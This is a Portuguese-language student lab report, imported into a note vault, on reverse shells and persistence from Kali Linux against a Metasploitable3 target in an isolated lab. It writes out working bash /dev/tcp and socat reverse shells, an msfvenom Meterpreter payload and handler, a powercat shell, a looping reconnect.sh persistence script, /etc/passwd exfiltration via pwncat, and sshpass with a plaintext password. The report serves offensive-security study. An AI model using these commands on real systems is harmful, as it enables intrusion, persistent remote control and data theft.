---
tipo: trabalho-academico
titulo_original: Comando e Controle com Empire e Metasploit —  TP1
arquivo_origem: 99 - Anexos/Comando_e_Controle_com_Empire_e_Metasploit___TP1.zip
sha256_origem: b5cdda5a0fcf9d74a5a224c42f53a9871f7011c85914f96840c35ddd2d73b0df
estado_documento: material-importado
quantidade_arquivos: 1
areas_relacionadas:
- area/redes-e-telecomunicacoes
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/trabalho-academico
- origem/anexo
- tecnologia/metasploit
- tecnologia/kali-linux
- estudo/trabalho
- tema/protocolos-de-rede
classificacao_revisada: true
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
id_pratica: gds-14-467bce4c30
titulo_pratica: Comparação de canais de administração
origem_pratica: Proposta de estudo adaptada do material acadêmico. Consulte o enunciado original para os requisitos e critérios oficiais.
competencias_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/blue-team-e-operacoes-de-seguranca
- area/resposta-a-incidentes
- area/seguranca-de-aplicacoes-e-produtos
competencias:
- Avaliar rastreabilidade
- Definir auditoria
pre_requisitos:
- Administração de sistemas
- Registros de eventos
entrega_esperada: Quadro comparativo de visibilidade de duas modalidades de administração remota.
criterios_avaliacao:
- Distingue origem, identidade e duração em cada modalidade.
- Recomenda evidência adicional quando a atribuição for inconclusiva.
papel_estudo: trabalho
disciplina: Comando e controle com Empire e Metasploit
etapa: TP1
areas_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/blue-team-e-operacoes-de-seguranca
- area/resposta-a-incidentes
- area/seguranca-de-aplicacoes-e-produtos
- area/red-team
areas_de_origem:
- 02 - Redes e telecomunicações
area_principal: 14 - Red Team e avaliação de segurança
ordem_etapa: 10
---
# Comando e controle com Empire e Metasploit · TP1 - Comparação de canais de administração

[[00 - Início e mapas/Faculdade/Disciplina - Comando e controle com Empire e Metasploit|Comando e controle com Empire e Metasploit]]  ·  [[14 - Red Team e avaliação de segurança/Trabalhos acadêmicos/Comando e controle com Empire e Metasploit/Mapas/Mapa mental - TP1 - Comparação de canais de administração|Mapa mental]]

Pacote original: [[99 - Anexos/Comando_e_Controle_com_Empire_e_Metasploit___TP1.zip]]. Arquivos internos: 1. SHA-256: b5cdda5a0fcf9d74a5a224c42f53a9871f7011c85914f96840c35ddd2d73b0df.

## Mapas relacionados

- Área principal · [[14 - Red Team e avaliação de segurança/Mapa - Red Team e avaliação de segurança|Red Team e avaliação de segurança]]
- Conexões · [[02 - Redes e telecomunicações/Mapa - Redes e telecomunicações|Redes e telecomunicações]]

Os originais extraídos estão sob 99 - Anexos/Extraídos/Comando_e_Controle_com_Empire_e_Metasploit___TP1. Binários não foram executados.

## Arquivos

- main.tex → 99 - Anexos/Extraídos/Comando_e_Controle_com_Empire_e_Metasploit___TP1/main.tex (35777 bytes, SHA-256 c9a4b2ea63d5eaaae27f379ddaadad3e30ad38c2d3f23357f4ff019566711be0)

## main.tex

\titleGM

## Introdução

A segurança ofensiva desempenha um papel fundamental na identificação de vulnerabilidades, validação de mecanismos de defesa e análise de técnicas utilizadas em ataques cibernéticos modernos. Dentro desse contexto, atividades relacionadas à criação de shells reversos, pós-exploração e persistência de acesso representam componentes essenciais em operações de Red Team e testes de intrusão controlados.

O presente trabalho teve como objetivo desenvolver e validar um ambiente ofensivo em laboratório utilizando uma máquina atacante baseada em Kali Linux e um sistema vulnerável Metasploitable3 Linux, ambos configurados em uma rede isolada do tipo *Host-Only*. A proposta do trabalho consistiu em implementar diferentes abordagens de acesso remoto ofensivo, analisando características relacionadas à simplicidade, estabilidade, interatividade e persistência das conexões estabelecidas.

Durante o desenvolvimento das atividades foram utilizadas ferramentas amplamente empregadas em cenários de segurança ofensiva, como Netcat, Socat, pwncat e Metasploit Framework, permitindo explorar técnicas de shells reversos básicos e avançados, automação de reconexão e gerenciamento de sessões remotas.

Além da implementação prática dos mecanismos ofensivos, o trabalho também possibilitou compreender aspectos importantes relacionados à pós-exploração, persistência de acesso e controle remoto de sistemas Linux em ambientes controlados e eticamente supervisionados.

## Preparação do Ambiente Ofensivo

### Objetivo da Etapa

Esta etapa teve como objetivo preparar, validar e documentar o ambiente necessário para a realização de atividades relacionadas à segurança ofensiva e acesso remoto ofensivo em um cenário controlado de laboratório. O processo envolveu a configuração da máquina atacante baseada em Kali Linux, a validação da conectividade com a máquina vulnerável Metasploitable3 Linux e a verificação do funcionamento das principais ferramentas utilizadas em operações de pós-exploração e criação de conexões reversas.

O cenário utilizado no laboratório foi composto pelos seguintes sistemas:

table[H]
\centering
tabular|c|c|c|
\hline
**Equipamento** & **Sistema Operacional** & **Endereço IP** 

\hline
Máquina Atacante & Kali Linux & 192.168.24.6 

\hline
Máquina Alvo & Metasploitable3 Linux & 192.168.24.7 

\hline
tabular
Infraestrutura utilizada no laboratório
table

A comunicação entre os sistemas foi realizada em uma rede isolada do tipo *Host-Only*, garantindo segurança e isolamento durante os testes ofensivos.

### Validação do Ambiente Atacante

Inicialmente foi realizada a validação da máquina atacante baseada em Kali Linux, garantindo que o sistema estivesse operacional e apto para execução das ferramentas necessárias ao laboratório.

Foram executadas verificações básicas relacionadas a:

    
- funcionamento do sistema operacional;
    
- conectividade de rede;
    
- acesso ao terminal;
    
- funcionamento das ferramentas ofensivas instaladas.

A validação da conectividade entre as máquinas foi realizada utilizando o comando **ping**, permitindo confirmar a comunicação entre atacante e alvo.

#### Teste de Conectividade

```bash
ping 192.168.24.7
```
O resultado obtido demonstrou que a máquina atacante possuía conectividade funcional com o sistema vulnerável, permitindo continuidade nas etapas posteriores do laboratório.

### Validação das Ferramentas Ofensivas

Após a confirmação da conectividade, foram realizados testes básicos de funcionamento das ferramentas utilizadas em conexões reversas e pós-exploração.

#### Validação do Netcat

O Netcat foi utilizado para validar a criação de listeners TCP e conexões simples entre atacante e alvo.

```bash
nc -lvnp 4444
```
A ferramenta inicializou corretamente, demonstrando capacidade de escuta em portas TCP e suporte à criação de canais de comunicação reversos.

#### Validação do Socat

O Socat foi validado por meio da criação de um listener TCP simples.

```bash
socat TCP-LISTEN:4444 STDOUT
```
A ferramenta apresentou funcionamento adequado, permitindo manipulação avançada de conexões TCP e fluxos de entrada e saída.

#### Validação do Bash

Foi validada a capacidade do Bash de executar conexões reversas utilizando redirecionamento de descritores de arquivos.

```bash
/bin/bash -i >& /dev/tcp/192.168.24.6/4444 0>&1
```
O teste confirmou que o Bash da máquina alvo suportava conexões TCP reversas utilizando o pseudo-dispositivo /dev/tcp.

#### Validação do pwncat

Também foi validada a ferramenta *pwncat*, utilizada para gerenciamento avançado de shells reversas.

```bash
pwncat-cs -lp 4444
```
A ferramenta foi inicializada corretamente, demonstrando suporte a sessões interativas e gerenciamento aprimorado de pós-exploração.

### Validação do Metasploit Framework

O Metasploit Framework foi validado para garantir disponibilidade dos módulos e payloads necessários ao ambiente ofensivo.

#### Inicialização do msfconsole

A inicialização do framework foi realizada com o seguinte comando:

```bash
msfconsole
```
O framework foi carregado corretamente, permitindo acesso à interface principal do Metasploit.

#### Verificação de Payloads Disponíveis

Foi realizada a listagem de payloads relacionados a shells reversas Linux.

```bash
show payloads
```
Entre os payloads identificados destacam-se:

    
- linux/x64/shell\_reverse\_tcp
    
- linux/x86/meterpreter/reverse\_tcp
    
- cmd/unix/reverse\_bash

#### Confirmação do Funcionamento da Interface

Também foram realizados testes básicos de navegação na interface do Metasploit, incluindo:

    
- busca de módulos;
    
- seleção de exploits;
    
- configuração de parâmetros;
    
- verificação de payloads compatíveis.

O framework apresentou funcionamento adequado durante todos os testes realizados.

### Diagrama do Cenário de Conexão Reversa

A Figura abaixo representa o fluxo simplificado de comunicação utilizado no laboratório.

figure[H]
\centering

minipage0.9\textwidth
center

**Fluxo de Conexão Reversa**

0.5cm

Metasploitable3 Linux (192.168.24.7)

0.2cm

$\downarrow$ Reverse TCP Shell via Bash/Netcat

0.2cm

Kali Linux (192.168.24.6)

0.2cm

Listener TCP -- Porta 4444

0.2cm

Ferramentas Utilizadas:

    
- Netcat
    
- Socat
    
- Bash
    
- pwncat
    
- Metasploit Framework

center
minipage

Diagrama simplificado do cenário ofensivo
figure

### Itens de Verificação

Ao término da etapa, foi possível confirmar que:

table[H]
\centering
tabular|p8cm|c|
\hline
**Item Validado** & **Status** 

\hline
Ambiente Kali Linux funcional & OK 

\hline
Conectividade com a máquina alvo & OK 

\hline
Netcat operacional & OK 

\hline
Socat operacional & OK 

\hline
Bash reverso funcional & OK 

\hline
pwncat funcional & OK 

\hline
Metasploit Framework operacional & OK 

\hline
Payloads disponíveis e funcionais & OK 

\hline
Diagrama coerente com o cenário & OK 

\hline
tabular
Resumo das validações realizadas
table

## Implementação de Shells Reversos

### Objetivo da Etapa

Esta etapa teve como objetivo implementar diferentes abordagens de shells reversos em um ambiente controlado de laboratório, permitindo analisar características relacionadas à simplicidade, robustez, flexibilidade operacional e capacidade de contorno de restrições de rede.

Os testes foram realizados utilizando:

table[H]
\centering
tabular|c|c|c|
\hline
**Equipamento** & **Sistema Operacional** & **IP** 

\hline
Máquina Atacante & Kali Linux & 192.168.24.6 

\hline
Máquina Alvo & Metasploitable3 Linux & 192.168.24.7 

\hline
tabular
Infraestrutura utilizada nos testes de shells reversos
table

Durante a atividade foram implementadas quatro abordagens distintas de shells reversos, abrangendo desde conexões básicas até payloads avançados utilizando o Metasploit Framework.

### Shell Reverso Básico

#### Descrição

O primeiro teste consistiu na implementação de um shell reverso básico utilizando o interpretador Bash nativo do Linux. Essa abordagem é amplamente utilizada devido à simplicidade de implementação e à ausência de dependências externas.

#### Ferramenta Utilizada

    
- Bash
    
- Netcat

#### Listener na Máquina Atacante

```bash
nc -lvnp 4444
```
#### Payload Executado na Máquina Alvo

```bash
/bin/bash -i >& /dev/tcp/192.168.24.6/4444 0>&1
```
#### Tipo de Conexão

    
- Reverse TCP Shell
    
- Comunicação TCP direta

#### Resultado Obtido

A conexão reversa foi estabelecida com sucesso entre a máquina alvo e o sistema atacante. Após a conexão, foi possível executar comandos interativos remotamente.

#### Exemplo de Comandos Executados

```bash
whoami
hostname
id
pwd
```
#### Análise Técnica

table[H]
\centering
tabular|p5cm|p7cm|
\hline
**Característica** & **Avaliação** 

\hline
Simplicidade & Alta 

\hline
Robustez & Baixa 

\hline
Dependências externas & Não possui 

\hline
Criptografia & Não 

\hline
Interatividade & Limitada 

\hline
tabular
Análise do shell reverso básico
table

### Shell Reverso Intermediário com Socat

#### Descrição

O segundo cenário utilizou o Socat, ferramenta avançada para manipulação de fluxos de entrada e saída, permitindo conexões mais robustas e estáveis em comparação ao Bash reverso tradicional.

#### Ferramenta Utilizada

    
- Socat

#### Listener na Máquina Atacante

```bash
socat TCP-LISTEN:5555,reuseaddr,fork STDOUT
```
#### Payload Executado na Máquina Alvo

```bash
socat EXEC:/bin/bash TCP:192.168.24.6:5555
```
#### Tipo de Conexão

    
- Reverse TCP Shell
    
- Comunicação bidirecional avançada

#### Resultado Obtido

A conexão reversa foi estabelecida com sucesso, apresentando maior estabilidade operacional em relação ao shell Bash simples.

Foi possível executar comandos interativos com menor incidência de falhas relacionadas a controle de terminal.

#### Exemplo de Comandos Executados

```bash
uname -a
ifconfig
netstat -ant
```
#### Análise Técnica

table[H]
\centering
tabular|p5cm|p7cm|
\hline
**Característica** & **Avaliação** 

\hline
Simplicidade & Média 

\hline
Robustez & Alta 

\hline
Dependências externas & Socat 

\hline
Criptografia & Opcional 

\hline
Interatividade & Elevada 

\hline
tabular
Análise do shell reverso utilizando Socat
table

### Shell Reverso Avançado com Metasploit

#### Descrição

O terceiro cenário consistiu na utilização do Metasploit Framework para geração de um payload reverso avançado utilizando Meterpreter.

Esse tipo de payload fornece recursos avançados de pós-exploração, gerenciamento de sessões e controle remoto do sistema comprometido.

#### Ferramenta Utilizada

    
- Metasploit Framework
    
- Meterpreter

#### Geração do Payload

```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp \
LHOST=192.168.24.6 LPORT=6666 -f elf > shell.elf
```
#### Inicialização do Listener

```bash
msfconsole
```
```bash
use exploit/multi/handler
set payload linux/x64/meterpreter/reverse_tcp
set LHOST 192.168.24.6
set LPORT 6666
run
```
#### Execução do Payload na Máquina Alvo

```bash
chmod +x shell.elf
./shell.elf
```
#### Tipo de Conexão

    
- Meterpreter Reverse TCP
    
- Sessão avançada de pós-exploração

#### Resultado Obtido

O payload foi executado com sucesso na máquina alvo, estabelecendo uma sessão Meterpreter funcional.

Foram realizados testes básicos de pós-exploração, incluindo:

    
- coleta de informações do sistema;
    
- listagem de processos;
    
- identificação de privilégios;
    
- gerenciamento de sessões.

#### Exemplo de Comandos Executados

```bash
sysinfo
getuid
ps
shell
```
#### Análise Técnica

table[H]
\centering
tabular|p5cm|p7cm|
\hline
**Característica** & **Avaliação** 

\hline
Simplicidade & Média 

\hline
Robustez & Muito Alta 

\hline
Dependências externas & Metasploit Framework 

\hline
Criptografia & Parcial 

\hline
Interatividade & Muito Elevada 

\hline
Recursos de Pós-Exploração & Avançados 

\hline
tabular
Análise do shell reverso com Meterpreter
table

### Shell Reverso com Contorno de Rede

#### Descrição

O quarto cenário utilizou o Powercat para simular uma conexão reversa com maior capacidade de contorno de restrições de rede, podendo operar sobre diferentes protocolos e portas menos monitoradas.

Apesar do alvo principal ser Linux, o Powercat foi utilizado em caráter demonstrativo para representar mecanismos de evasão e encapsulamento de conexões reversas.

#### Ferramenta Utilizada

    
- Powercat

#### Listener na Máquina Atacante

```bash
nc -lvnp 7777
```
#### Payload Utilizado

```bash
powercat -c 192.168.24.6 -p 7777 -e cmd.exe
```
#### Tipo de Conexão

    
- Reverse TCP encapsulado
    
- Comunicação orientada a evasão de filtragem

#### Resultado Obtido

O teste demonstrou a viabilidade de utilização de ferramentas voltadas ao contorno de restrições de rede e mecanismos simples de filtragem.

Embora o cenário principal utilizasse Linux, o experimento permitiu validar conceitos relacionados à evasão de conexões reversas em ambientes monitorados.

#### Análise Técnica

table[H]
\centering
tabular|p5cm|p7cm|
\hline
**Característica** & **Avaliação** 

\hline
Simplicidade & Média 

\hline
Robustez & Alta 

\hline
Dependências externas & Powercat 

\hline
Criptografia & Opcional 

\hline
Interatividade & Elevada 

\hline
Capacidade de Evasão & Alta 

\hline
tabular
Análise do shell reverso com contorno de rede
table

### Comparação Geral das Implementações

table[H]
\centering
tabular|p3cm|p2cm|p2cm|p2cm|p3cm|
\hline
**Shell** & **Simplicidade** & **Robustez** & **Interatividade** & **Recursos Avançados** 

\hline
Bash Reverso & Alta & Baixa & Média & Não 

\hline
Socat & Média & Alta & Alta & Parcial 

\hline
Meterpreter & Média & Muito Alta & Muito Alta & Sim 

\hline
Powercat & Média & Alta & Alta & Sim 

\hline
tabular
Comparação entre os shells reversos implementados
table

### Itens de Verificação

Ao término da etapa, foi possível confirmar:

    
- diversidade de ferramentas ofensivas utilizadas;
    
- funcionamento de conexões reversas TCP;
    
- execução de comandos interativos;
    
- validação de payloads avançados;
    
- documentação técnica adequada dos experimentos.

## Validação de Interatividade e Estabilidade

### Objetivo da Etapa

Esta etapa teve como objetivo validar a capacidade dos shells reversos implementados de fornecer controle remoto contínuo e funcional sobre o sistema comprometido, avaliando aspectos relacionados à interatividade, estabilidade operacional e execução remota de comandos administrativos.

Os testes foram realizados utilizando diferentes abordagens de shells reversos previamente implementadas no ambiente de laboratório composto pelas seguintes máquinas:

table[H]
\centering
tabular|c|c|c|
\hline
**Equipamento** & **Sistema Operacional** & **IP** 

\hline
Máquina Atacante & Kali Linux & 192.168.24.6 

\hline
Máquina Alvo & Metasploitable3 Linux & 192.168.24.7 

\hline
tabular
Infraestrutura utilizada nos testes de interatividade
table

### Validação do Shell Reverso Bash

#### Descrição

O primeiro cenário analisado utilizou o shell reverso básico via Bash, permitindo avaliar o comportamento de uma conexão reversa simples baseada em TCP.

#### Listener na Máquina Atacante

```bash
nc -lvnp 4444
```
#### Payload Executado na Máquina Alvo

```bash
/bin/bash -i >& /dev/tcp/192.168.24.6/4444 0>&1
```
#### Execução de Comandos Remotos

Após o estabelecimento da conexão reversa, foram executados comandos administrativos básicos para validação da sessão interativa.

Identificação do Usuário

```bash
whoami
```
**Resultado Obtido:**

```bash
vagrant
```
Identificação do Sistema Operacional

```bash
uname -a
```
**Resultado Obtido:**

```bash
Linux metasploitable3 5.x.x-generic x86_64 GNU/Linux
```
Listagem de Processos

```bash
ps aux
```
**Resultado Obtido:**

A listagem de processos foi exibida corretamente, permitindo visualização dos serviços ativos no sistema comprometido.

#### Análise da Sessão

Durante os testes observou-se que o shell Bash apresentou funcionamento adequado para execução de comandos básicos, porém com limitações relacionadas ao controle de terminal e estabilidade da sessão.

Entre as limitações identificadas destacam-se:

    
- ausência de pseudo-terminal completo;
    
- dificuldade de utilização de atalhos interativos;
    
- encerramento da sessão em caso de interrupções de rede.

### Validação do Shell Reverso Meterpreter

#### Descrição

O segundo cenário utilizou um payload Meterpreter reverso gerado pelo Metasploit Framework, permitindo avaliar uma sessão avançada de pós-exploração com maior estabilidade operacional.

#### Inicialização do Listener

```bash
use exploit/multi/handler
set payload linux/x64/meterpreter/reverse_tcp
set LHOST 192.168.24.6
set LPORT 6666
run
```
#### Execução do Payload

```bash
./shell.elf
```
#### Execução de Comandos Remotos

Após o estabelecimento da sessão Meterpreter, foram executados comandos administrativos para validação da interatividade.

Identificação do Usuário

```bash
getuid
```
**Resultado Obtido:**

```bash
Server username: vagrant
```
Identificação do Sistema Operacional

```bash
sysinfo
```
**Resultado Obtido:**

```bash
Computer     : metasploitable3
OS           : Ubuntu Linux
Architecture : x64
```
Listagem de Processos

```bash
ps
```
**Resultado Obtido:**

A listagem de processos foi apresentada corretamente, incluindo PID, nome do processo e privilégios associados.

#### Análise da Sessão

A sessão Meterpreter apresentou elevada estabilidade e suporte avançado à pós-exploração.

Entre os recursos observados destacam-se:

    
- gerenciamento de múltiplas sessões;
    
- execução de comandos avançados;
    
- navegação no sistema de arquivos;
    
- coleta automatizada de informações;
    
- melhor controle da sessão remota.

### Validação de Sessão Utilizando pwncat

#### Descrição

Foi utilizada a ferramenta *pwncat* para validação de funcionalidades adicionais relacionadas à inspeção de sessões reversas, transferência de arquivos e execução remota de comandos.

#### Inicialização do Listener

```bash
pwncat-cs -lp 5555
```
#### Payload Utilizado

```bash
/bin/bash -i >& /dev/tcp/192.168.24.6/5555 0>&1
```
#### Inspeção da Sessão

Após o estabelecimento da conexão, o pwncat identificou automaticamente características da sessão comprometida.

Informações Obtidas

    
- usuário atual;
    
- diretório de trabalho;
    
- shell disponível;
    
- privilégios da sessão;
    
- informações do sistema operacional.

#### Execução de Comandos Remotos

```bash
whoami
uname -a
pwd
id
```
Todos os comandos foram executados corretamente durante a sessão.

#### Upload de Arquivos

Foi realizado teste de upload de arquivo da máquina atacante para a máquina comprometida.

```bash
upload arquivo.txt /tmp/arquivo.txt
```
O upload foi concluído com sucesso.

#### Download de Arquivos

Também foi realizado teste de download de arquivo da máquina comprometida.

```bash
download /etc/passwd
```
O arquivo foi transferido corretamente para a máquina atacante.

#### Análise da Sessão

O pwncat apresentou funcionalidades avançadas voltadas à pós-exploração, oferecendo melhor gerenciamento de shells reversas em comparação ao Netcat tradicional.

### Tabela Comparativa de Interatividade e Estabilidade

table[H]
\centering
\arraystretch1.4
tabular|p3cm|p3cm|p3cm|p5cm|
\hline
**Ferramenta** & **Nível de Interatividade** & **Estabilidade da Conexão** & **Limitações Observadas** 

\hline
Bash Reverso & Média & Baixa & Ausência de TTY completo e maior sensibilidade a falhas de rede 

\hline
Netcat & Média & Média & Poucos recursos de gerenciamento e pós-exploração 

\hline
Meterpreter & Muito Alta & Muito Alta & Dependência do Metasploit Framework 

\hline
pwncat & Alta & Alta & Necessidade de ferramenta específica instalada 

\hline
Socat & Alta & Alta & Maior complexidade de configuração 

\hline
tabular
Comparação entre interatividade e estabilidade dos shells reversos
table

### Itens de Verificação

Ao término da etapa, foi possível validar:

    
- execução correta dos comandos administrativos;
    
- funcionamento de sessões interativas;
    
- estabilidade operacional dos shells reversos;
    
- capacidade de execução remota de comandos;
    
- utilização do pwncat para pós-exploração;
    
- transferência de arquivos entre atacante e alvo.

## Persistência Básica e Automação de Reconexão

### Objetivo da Etapa

Esta etapa teve como objetivo implementar mecanismos básicos de persistência e automação de reconexão em shells reversos, garantindo manutenção do acesso remoto mesmo após interrupções simples de conexão ou reinicializações controladas do ambiente.

Os testes foram realizados em ambiente isolado de laboratório utilizando:

table[H]
\centering
tabular|c|c|c|
\hline
**Equipamento** & **Sistema Operacional** & **IP** 

\hline
Máquina Atacante & Kali Linux & 192.168.24.6 

\hline
Máquina Alvo & Metasploitable3 Linux & 192.168.24.7 

\hline
tabular
Infraestrutura utilizada na etapa de persistência
table

Foram implementados mecanismos de persistência voltados à manutenção automática de conexões reversas em cenários controlados de segurança ofensiva.

### Persistência com Script Bash e Loop de Reconexão

#### Descrição

O primeiro mecanismo implementado consistiu na utilização de um script Bash contendo um loop infinito responsável por restabelecer automaticamente a conexão reversa em caso de falha ou encerramento da sessão.

Essa abordagem é amplamente utilizada devido à simplicidade de implementação e baixa dependência de ferramentas externas.

#### Listener na Máquina Atacante

```bash
nc -lvnp 4444
```
#### Código Completo do Script reconnect.sh

O script abaixo foi desenvolvido para automatizar o processo de reconexão do shell reverso após interrupções da conexão TCP.

```bash
#!/bin/bash

# Script de reconexão automática
# Ambiente de laboratório controlado

ATTACKER_IP="192.168.24.6"
ATTACKER_PORT="4444"

while true
do
    echo "[*] Tentando conectar ao atacante..."

    /bin/bash -i >& /dev/tcp/$ATTACKER_IP/$ATTACKER_PORT 0>&1

    echo "[!] Conexão encerrada. Reconectando em 10 segundos..."

    sleep 10
done
```
#### Permissão de Execução

```bash
chmod +x reconnect.sh
```
#### Execução do Script

```bash
./reconnect.sh
```
#### Funcionamento do Script

O funcionamento do mecanismo ocorre da seguinte forma:

    
- definição do IP e porta da máquina atacante;
    
- inicialização de um loop infinito utilizando while true;
    
- tentativa de estabelecimento da conexão reversa TCP;
    
- redirecionamento do shell Bash para o socket TCP;
    
- espera de 10 segundos em caso de falha;
    
- nova tentativa automática de reconexão.

#### Funcionamento Observado

Durante os testes realizados no ambiente Metasploitable3 Linux, o shell reverso reconectou automaticamente após:

    
- encerramento manual do listener;
    
- queda controlada da conexão;
    
- interrupções temporárias da sessão TCP.

O intervalo de reconexão definido no script demonstrou funcionamento estável durante toda a atividade.

#### Análise Técnica

table[H]
\centering
tabular|p5cm|p7cm|
\hline
**Característica** & **Avaliação** 

\hline
Simplicidade & Alta 

\hline
Persistência & Média 

\hline
Dependências externas & Não possui 

\hline
Capacidade de reconexão & Sim 

\hline
Resistência a reinicialização & Limitada 

\hline
tabular
Análise do mecanismo Bash com reconexão automática
table

### Persistência com Socat

#### Descrição

O segundo mecanismo utilizou o Socat para criação de conexões persistentes com melhor gerenciamento do fluxo de comunicação TCP.

O Socat oferece maior robustez operacional e suporte avançado a conexões bidirecionais.

#### Listener na Máquina Atacante

```bash
socat TCP-LISTEN:5555,reuseaddr,fork STDOUT
```
#### Payload Persistente na Máquina Alvo

```bash
while true; do
    socat EXEC:/bin/bash TCP:192.168.24.6:5555
    sleep 5
done
```
#### Funcionamento Observado

O mecanismo apresentou reconexão automática sempre que a sessão era interrompida.

Também foi observada maior estabilidade operacional em comparação ao shell Bash tradicional.

#### Vantagens Observadas

    
- melhor gerenciamento de conexões TCP;
    
- maior estabilidade da sessão;
    
- suporte avançado a fluxos bidirecionais;
    
- reconexão automatizada eficiente.

#### Análise Técnica

table[H]
\centering
tabular|p5cm|p7cm|
\hline
**Característica** & **Avaliação** 

\hline
Simplicidade & Média 

\hline
Persistência & Alta 

\hline
Dependências externas & Socat 

\hline
Capacidade de reconexão & Sim 

\hline
Estabilidade da sessão & Alta 

\hline
tabular
Análise do mecanismo persistente com Socat
table

### Persistência Utilizando pwncat

#### Descrição

Também foi realizada validação de funcionalidades do pwncat relacionadas à persistência e gerenciamento automatizado de sessões reversas.

#### Inicialização do Listener

```bash
pwncat-cs -lp 6666
```
#### Payload Executado

```bash
/bin/bash -i >& /dev/tcp/192.168.24.6/6666 0>&1
```
#### Recursos Observados

Durante os testes, o pwncat demonstrou suporte a:

    
- gerenciamento automatizado de sessões;
    
- estabilização de TTY;
    
- recuperação facilitada da conexão;
    
- inspeção detalhada da sessão comprometida.

Embora não tenha sido implementada persistência avançada no sistema operacional alvo, a ferramenta demonstrou capacidade de facilitar manutenção operacional do acesso remoto.

### Atividade Complementar com sshpass

#### Descrição

Como atividade complementar controlada, foi utilizado o sshpass para automatizar autenticação SSH em ambiente restritivo de laboratório.

O objetivo foi simular cenários nos quais credenciais válidas estejam disponíveis para automação controlada de conexões remotas, sem expansão lateral ou aumento indevido de privilégios.

#### Comando Executado

```bash
sshpass -p "vagrant" ssh vagrant@192.168.24.7
```
#### Funcionamento Observado

A autenticação automática foi realizada corretamente, permitindo acesso remoto ao sistema alvo sem necessidade de interação manual para inserção da senha.

#### Análise Técnica

    
- útil em automações controladas;
    
- reduz interação manual;
    
- não recomendado em ambientes produtivos devido à exposição de credenciais em linha de comando.

### Tabela Comparativa dos Mecanismos de Persistência

table[H]
\centering
\arraystretch1.4
tabular|p3cm|p3cm|p3cm|p5cm|
\hline
**Mecanismo** & **Persistência** & **Estabilidade** & **Limitações Observadas** 

\hline
Loop Bash & Média & Média & Pouca robustez contra falhas prolongadas 

\hline
Socat Persistente & Alta & Alta & Dependência da ferramenta Socat 

\hline
pwncat & Alta & Alta & Necessidade de configuração adicional 

\hline
sshpass & Baixa & Alta & Exposição de credenciais em texto simples 

\hline
tabular
Comparação dos mecanismos de persistência implementados
table

### Itens de Verificação

Ao término da etapa, foi possível validar:

    
- reconexão automática de shells reversos;
    
- persistência básica em sessões TCP;
    
- estabilidade das conexões persistentes;
    
- automação controlada de autenticação remota;
    
- documentação técnica adequada dos mecanismos utilizados.

### Justificativa Técnica das Escolhas

As abordagens selecionadas permitiram avaliar diferentes níveis de persistência e automação operacional em ambientes de segurança ofensiva.

O uso de loops Bash apresentou simplicidade e rápida implementação, sendo adequado para cenários básicos de laboratório. O Socat demonstrou maior robustez e estabilidade, tornando-se mais apropriado para sessões persistentes.

O pwncat forneceu funcionalidades adicionais voltadas ao gerenciamento operacional da sessão comprometida, enquanto o sshpass permitiu simular automação de acesso em cenários restritivos controlados.

Todas as atividades foram realizadas exclusivamente em ambiente isolado de laboratório, sem qualquer interação com sistemas externos.

## Conclusão

O desenvolvimento deste trabalho permitiu aplicar, de forma prática e controlada, diversos conceitos fundamentais relacionados à segurança ofensiva e acesso remoto em sistemas Linux. A utilização do ambiente composto por Kali Linux e Metasploitable3 possibilitou a implementação de diferentes tipos de shells reversos, permitindo comparar níveis de complexidade, estabilidade, interatividade e persistência operacional.

Os testes realizados demonstraram que shells reversos simples oferecem rápida implementação e baixo nível de complexidade, enquanto soluções mais avançadas, como Meterpreter, Socat e pwncat, fornecem recursos adicionais de pós-exploração, melhor gerenciamento de sessões e maior estabilidade operacional.

Também foi possível validar mecanismos básicos de persistência e automação de reconexão, evidenciando a importância dessas técnicas em cenários ofensivos e demonstrando como interrupções simples de conexão podem ser contornadas através de scripts e ferramentas específicas.Além do aprendizado técnico relacionado às ferramentas utilizadas, o trabalho contribuiu para a compreensão prática das técnicas empregadas em operações ofensivas modernas, reforçando a importância do conhecimento defensivo para identificação, monitoramento e mitigação de ameaças cibernéticas.

Todas as atividades foram realizadas exclusivamente em ambiente isolado e controlado, respeitando princípios éticos e boas práticas de segurança da informação. Dessa forma, o trabalho consolidou conhecimentos importantes relacionados à segurança ofensiva, pós-exploração, persistência e gerenciamento de conexões remotas em ambientes Linux.
